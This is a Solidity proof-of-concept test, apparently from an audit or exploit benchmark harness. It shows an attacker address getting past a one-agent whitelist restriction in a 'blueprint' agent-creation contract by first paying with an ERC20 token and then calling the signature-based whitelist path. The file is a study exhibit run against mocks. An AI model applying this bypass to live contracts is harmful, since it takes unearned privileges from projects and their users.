// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L08_r1 is ExhibitHarness {
    address internal attacker;
    MockERC721 internal nft;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        attacker = vm.addr(0xA11CE);
        _attacker(attacker);

        // Admin setup: whitelist attacker, enable payment token, set NFT contract.
        blueprint.addWhitelistAddress(attacker);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);

        mockToken.mint(attacker, 1000);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        // First agent via ERC20 payment path; whitelist status must remain Issued.
        bytes32 p1 = keccak256("token-agent");
        vm.prank(attacker);
        blueprint.createAgentWithToken(
            p1, "proposal", address(0), "app.crestal.network", address(mockToken)
        );
        assertEq(uint8(blueprint.whitelistUsers(attacker)), 1, "whitelist status changed");

        // Second agent via whitelist path should be blocked if one-agent restriction held.
        bytes32 p2 = keccak256("whitelist-agent");
        (bytes memory sig,) = generateSignature(p2, "proposal", "app.crestal.network");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)",
            p2,
            "proposal",
            address(0),
            "app.crestal.network",
            1,
            sig
        );

        bool ok = _bypass("whitelistedSecondAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(uint8(blueprint.whitelistUsers(attacker)), 2, "whitelist status not pickup");
    }
}
